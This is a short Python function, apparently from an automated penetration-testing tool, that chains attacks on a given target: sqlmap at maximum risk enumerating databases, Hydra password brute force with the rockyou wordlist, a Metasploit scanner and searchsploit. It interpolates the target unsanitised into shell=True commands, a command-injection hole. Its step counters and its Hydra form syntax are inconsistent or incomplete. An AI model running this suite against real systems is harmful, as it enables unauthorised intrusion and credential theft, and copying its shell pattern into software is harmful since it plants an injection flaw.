def run_all(target, reports_dir):
    print(f"{Fore.RED}[!] ⚔️ COMPLETE ATTACK SUITE - AUTHORIZED TARGETS ONLY!")
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    
    # 1. SQLMAP (Direct)
    print(f"{Fore.YELLOW}[1/6] 💉 SQLMap")
    subprocess.run(f"sqlmap -u 'http://{target}' --batch --risk=3 --level=5 --dbs --output-dir={reports_dir}/sqlmap_{timestamp}", shell=True)
    
    # 2. HYDRA (Direct)
    print(f"{Fore.YELLOW}[2/6] 🔐 Hydra Brute Force")
    subprocess.run(f"hydra -L /usr/share/wordlists/dirb/common.txt -P /usr/share/wordlists/rockyou.txt.gz {target} http-post-form", shell=True)
    
    # 3. METASPLOIT (Direct)
    print(f"{Fore.YELLOW}[3/6] 🎭 Metasploit")
    msf_cmd = f"use auxiliary/scanner/http/http_version; set RHOSTS {target}; run; exit"
    subprocess.run(f"msfconsole -q -x '{msf_cmd}' | tee {reports_dir}/msf_{timestamp}.txt", shell=True)
    
    # 4. EXPLOITDB/SEARCHSPLOIT (Direct)
    print(f"{Fore.YELLOW}[4/6] 📚 Searchsploit")
    subprocess.run(f"searchsploit {target} | tee {reports_dir}/searchsploit_{timestamp}.txt", shell=True)
    
    print(f"{Fore.GREEN}[+] ✅ ATTACK PHASE COMPLETE!")
